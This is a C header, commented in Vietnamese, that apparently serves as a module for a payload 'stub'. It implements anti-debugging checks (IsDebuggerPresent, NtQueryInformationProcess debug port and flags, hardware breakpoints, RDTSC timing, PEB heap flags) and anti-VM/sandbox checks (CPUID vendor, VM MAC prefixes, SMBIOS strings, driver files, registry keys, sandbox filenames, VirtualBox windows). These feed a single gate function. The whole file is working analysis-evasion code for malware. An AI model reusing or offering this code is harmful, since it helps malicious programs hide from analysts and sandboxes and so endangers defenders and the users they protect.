/*
 * anti_analysis.h - Anti-Debug + Anti-VM techniques
 * Tham khao: al-khaser (github.com/ayoubfaouzi/al-khaser)
 * Include vao stub.c: #include "anti_analysis.h"
 *
 * Ky thuat implement:
 *   Anti-Debug:
 *     1. IsDebuggerPresent (basic)
 *     2. NtQueryInformationProcess (ProcessDebugPort) - advanced
 *     3. Hardware Breakpoints via GetThreadContext
 *     4. RDTSC Timing Attack (CPUID forced VM exit)
 *     5. Heap Flags / NtGlobalFlag via PEB
 *   Anti-VM:
 *     6. CPUID Hypervisor bit + Vendor string
 *     7. MAC Address (VMware/VBox/Xen prefixes)
 *     8. SMBIOS Firmware Tables
 *     9. File system artifacts (VBox/VMware drivers)
 *    10. Sandbox filename detection
 */

#pragma once
#ifndef ANTI_ANALYSIS_H
#define ANTI_ANALYSIS_H

#include <windows.h>
#include <intrin.h>
#include <stdint.h>
#include <iphlpapi.h>

#pragma comment(lib, "iphlpapi.lib")

/* NtQueryInformationProcess typedef */
typedef NTSTATUS (NTAPI *pfnNtQueryInfo)(
    HANDLE, UINT, PVOID, ULONG, PULONG);

/* ════════════════════════════════════════════
   ANTI-DEBUG
   ════════════════════════════════════════════ */

/* 1. IsDebuggerPresent – basic WinAPI */
static int aad_basic(void) {
    return IsDebuggerPresent() ? 1 : 0;
}

/* 2. NtQueryInformationProcess (ProcessDebugPort)
   Tra ve 0xFFFFFFFF neu process dang bi debug.
   Manh hon IsDebuggerPresent vi kho bi hook hon.
   [al-khaser: AntiDebug/NtQueryInformationProcess.cpp] */
static int aad_nt_query_debug_port(void) {
    pfnNtQueryInfo fn = (pfnNtQueryInfo)GetProcAddress(
        GetModuleHandleA("ntdll.dll"),
        "NtQueryInformationProcess");
    if (!fn) return 0;

    DWORD_PTR debug_port = 0;
    NTSTATUS st = fn(GetCurrentProcess(),
                     7,   /* ProcessDebugPort */
                     &debug_port, sizeof(debug_port), NULL);
    return (st == 0 && debug_port != 0) ? 1 : 0;
}

/* 3. NtQueryInformationProcess (ProcessDebugFlags)
   Tra ve 0 neu dang bi debug (nguoc lai voi ProcessDebugPort).
   [al-khaser: AntiDebug/NtQueryInformationProcess.cpp] */
static int aad_nt_query_debug_flags(void) {
    pfnNtQueryInfo fn = (pfnNtQueryInfo)GetProcAddress(
        GetModuleHandleA("ntdll.dll"),
        "NtQueryInformationProcess");
    if (!fn) return 0;

    DWORD flags = 0;
    NTSTATUS st = fn(GetCurrentProcess(),
                     0x1F, /* ProcessDebugFlags */
                     &flags, sizeof(flags), NULL);
    return (st == 0 && flags == 0) ? 1 : 0;
}

/* 4. Hardware Breakpoints via GetThreadContext
   Debugger dat breakpoint = set DR0-DR3 registers.
   Doc thread context, kiem tra DR registers.
   [al-khaser: AntiDebug/HardwareBreakpoints.cpp] */
static int aad_hardware_breakpoints(void) {
    CONTEXT ctx;
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (!GetThreadContext(GetCurrentThread(), &ctx))
        return 0;
#ifdef _WIN64
    return (ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3) ? 1 : 0;
#else
    return (ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3) ? 1 : 0;
#endif
}

/* 5. RDTSC Timing Attack
   CPUID force VM exit -> RDTSC do elapsed time.
   Neu > nguong: co kha nang dang bi emulate/debug.
   [al-khaser: TimingAttacks/RDTSC.cpp] */
static int aad_rdtsc_timing(void) {
    int cpuinfo[4];
    __cpuid(cpuinfo, 0);

    uint64_t t1 = __rdtsc();
    __cpuid(cpuinfo, 0);  /* Force serialization / VM exit */
    uint64_t t2 = __rdtsc();

    /* Elapsed > 1000 cycles = suspicious (emulator/VM overhead) */
    return ((t2 - t1) > 1000) ? 1 : 0;
}

/* 6. Heap Flags via PEB
   Debugger set HEAP_TAIL_CHECKING_ENABLED | HEAP_FREE_CHECKING_ENABLED
   [al-khaser: AntiDebug/HeapFlags.cpp] */
static int aad_heap_flags(void) {
    int detected = 0;
#ifdef _WIN64
    __try {
        uint8_t *peb  = (uint8_t*)__readgsqword(0x60);
        uint8_t *heap = *(uint8_t**)(peb + 0x30);
        uint32_t flags = *(uint32_t*)(heap + 0x70);
        uint32_t fflags= *(uint32_t*)(heap + 0x74);
        detected = (flags & ~0x2) || (fflags != 0);
    } __except(EXCEPTION_EXECUTE_HANDLER) {}
#else
    __try {
        uint8_t *peb  = (uint8_t*)__readfsdword(0x30);
        uint8_t *heap = *(uint8_t**)(peb + 0x18);
        uint32_t flags = *(uint32_t*)(heap + 0x40);
        uint32_t fflags= *(uint32_t*)(heap + 0x44);
        detected = (flags & ~0x2) || (fflags != 0);
    } __except(EXCEPTION_EXECUTE_HANDLER) {}
#endif
    return detected;
}

/* ════════════════════════════════════════════
   ANTI-VM
   ════════════════════════════════════════════ */

/* 7. CPUID Hypervisor bit + Vendor
   [al-khaser: AntiVM/CPUID.cpp] */
static int avm_cpuid(void) {
    int info[4];
    /* Leaf 1: ECX bit 31 = hypervisor present */
    __cpuid(info, 1);
    if ((info[2] >> 31) & 1) return 1;

    /* Leaf 0x40000000: hypervisor vendor string */
    __cpuid(info, 0x40000000);
    char vendor[13] = {0};
    memcpy(vendor,     &info[1], 4);
    memcpy(vendor + 4, &info[2], 4);
    memcpy(vendor + 8, &info[3], 4);

    const char *vm_vendors[] = {
        "VMwareVMware", "VBoxVBoxVBox",
        "Microsoft Hv", "KVMKVMKVM\0\0\0",
        "XenVMMXenVMM", "prl hyperv  ",
        NULL
    };
    for (int i = 0; vm_vendors[i]; i++) {
        if (memcmp(vendor, vm_vendors[i], 12) == 0)
            return 1;
    }
    return 0;
}

/* 8. MAC Address prefix detection
   VMware/VBox/Xen co MAC prefix dac trung.
   [al-khaser: AntiVM/Generic.cpp] */
static int avm_mac_address(void) {
    /* Known VM MAC prefixes (OUI) */
    static const uint8_t vm_macs[][3] = {
        {0x08, 0x00, 0x27},  /* VirtualBox */
        {0x00, 0x05, 0x69},  /* VMware     */
        {0x00, 0x0C, 0x29},  /* VMware     */
        {0x00, 0x1C, 0x14},  /* VMware     */
        {0x00, 0x50, 0x56},  /* VMware     */
        {0x00, 0x1C, 0x42},  /* Parallels  */
        {0x00, 0x16, 0x3E},  /* Xen        */
        {0x0A, 0x00, 0x27},  /* Hybrid Analysis */
    };

    IP_ADAPTER_INFO adapters[16];
    DWORD sz = sizeof(adapters);
    if (GetAdaptersInfo(adapters, &sz) != ERROR_SUCCESS)
        return 0;

    IP_ADAPTER_INFO *a = adapters;
    while (a) {
        if (a->AddressLength >= 3) {
            for (int i = 0; i < 8; i++) {
                if (memcmp(a->Address, vm_macs[i], 3) == 0)
                    return 1;
            }
        }
        a = a->Next;
    }
    return 0;
}

/* 9. SMBIOS Firmware Table check
   VirtualBox/VMware de lai chuoi trong SMBIOS.
   [al-khaser: AntiVM/Firmware.cpp] */
static int avm_smbios(void) {
    /* Doc SMBIOS raw firmware table */
    DWORD sz = GetSystemFirmwareTable('RSMB', 0, NULL, 0);
    if (!sz || sz > 1024*1024) return 0;

    uint8_t *buf = (uint8_t*)HeapAlloc(
        GetProcessHeap(), 0, sz);
    if (!buf) return 0;

    GetSystemFirmwareTable('RSMB', 0, buf, sz);

    /* Chuoi dac trung cua VM trong SMBIOS */
    const char *vm_strings[] = {
        "VBOX",       "VirtualBox",
        "VMware",     "VMWARE",
        "QEMU",       "Bochs",
        "innotek",    "Oracle",
        NULL
    };

    int detected = 0;
    for (int i = 0; vm_strings[i] && !detected; i++) {
        size_t slen = lstrlenA(vm_strings[i]);
        for (DWORD j = 0; j + slen <= sz; j++) {
            if (memcmp(buf + j, vm_strings[i], slen) == 0) {
                detected = 1; break;
            }
        }
    }
    HeapFree(GetProcessHeap(), 0, buf);
    return detected;
}

/* 10. File system artifacts
    VBox/VMware de lai driver files.
    [al-khaser: AntiVM/VirtualBox.cpp, VMware.cpp] */
static int avm_filesystem(void) {
    const char *vm_files[] = {
        "C:\\Windows\\System32\\drivers\\VBoxMouse.sys",
        "C:\\Windows\\System32\\drivers\\VBoxGuest.sys",
        "C:\\Windows\\System32\\drivers\\VBoxSF.sys",
        "C:\\Windows\\System32\\drivers\\VBoxVideo.sys",
        "C:\\Windows\\System32\\vboxdisp.dll",
        "C:\\Windows\\System32\\vboxhook.dll",
        "C:\\Windows\\System32\\drivers\\vmmouse.sys",
        "C:\\Windows\\System32\\drivers\\vmhgfs.sys",
        "C:\\Windows\\System32\\drivers\\vmci.sys",
        "C:\\Windows\\System32\\drivers\\vmmemctl.sys",
        NULL
    };
    for (int i = 0; vm_files[i]; i++) {
        if (GetFileAttributesA(vm_files[i])
            != INVALID_FILE_ATTRIBUTES)
            return 1;
    }
    return 0;
}

/* 11. Sandbox filename detection
    Sandbox thuong dat ten file la sample.exe, malware.exe...
    [al-khaser: Generic/FilenameChecks.cpp] */
static int avm_sandbox_filename(void) {
    char path[MAX_PATH];
    GetModuleFileNameA(NULL, path, MAX_PATH);

    /* Chuyen sang lowercase de so sanh */
    char lower[MAX_PATH];
    for (int i = 0; path[i]; i++)
        lower[i] = (path[i]>='A'&&path[i]<='Z')
                   ? path[i]+32 : path[i];
    lower[lstrlenA(path)] = 0;

    const char *bad_names[] = {
        "sample.exe",  "malware.exe", "virus.exe",
        "sandbox.exe", "test.exe",    "trojan.exe",
        "infected.exe","cuckoo",      NULL
    };
    for (int i = 0; bad_names[i]; i++) {
        if (strstr(lower, bad_names[i]))
            return 1;
    }
    return 0;
}

/* 12. Registry artifacts - hoat dong tren moi Windows
   [al-khaser: AntiVM/VirtualBox.cpp] */
static int avm_registry(void) {
    const char *keys[] = {
        "SOFTWARE\\Oracle\\VirtualBox Guest Additions",
        "HARDWARE\\ACPI\\DSDT\\VBOX__",
        "HARDWARE\\ACPI\\FADT\\VBOX__",
        "HARDWARE\\ACPI\\RSDT\\VBOX__",
        "SYSTEM\\ControlSet001\\Services\\VBoxGuest",
        "SYSTEM\\ControlSet001\\Services\\VBoxMouse",
        "SYSTEM\\ControlSet001\\Services\\VBoxService",
        "SYSTEM\\ControlSet001\\Services\\VBoxSF",
        "SOFTWARE\\VMware, Inc.\\VMware Tools",
        "SOFTWARE\\Microsoft\\Virtual Machine\\Guest\\Parameters",
        NULL
    };
    for (int i = 0; keys[i]; i++) {
        HKEY hk;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, keys[i],
                          0, KEY_READ, &hk) == ERROR_SUCCESS) {
            RegCloseKey(hk);
            return 1;
        }
    }
    return 0;
}

static int avm_vbox_window(void) {
    return (FindWindowA("VBoxTrayToolWndClass", NULL) != NULL
         || FindWindowA("VBoxTrayToolWnd",      NULL) != NULL)
           ? 1 : 0;
}
static int anti_analysis_check(void) {
    /* Anti-Debug checks */
    if (aad_basic())                return 1;
    if (aad_nt_query_debug_port())  return 1;
    if (aad_nt_query_debug_flags()) return 1;
    if (aad_hardware_breakpoints()) return 1;
    if (aad_rdtsc_timing())         return 1;
    if (aad_heap_flags())           return 1;

    /* Anti-VM / Anti-Sandbox checks */
    if (avm_cpuid())                return 1;
    if (avm_mac_address())          return 1;
    if (avm_smbios())               return 1;
    if (avm_filesystem())           return 1;
    if (avm_sandbox_filename())     return 1;
    if (avm_registry())             return 1;
    if (avm_vbox_window())          return 1;

    return 0;
}

#endif /* ANTI_ANALYSIS_H */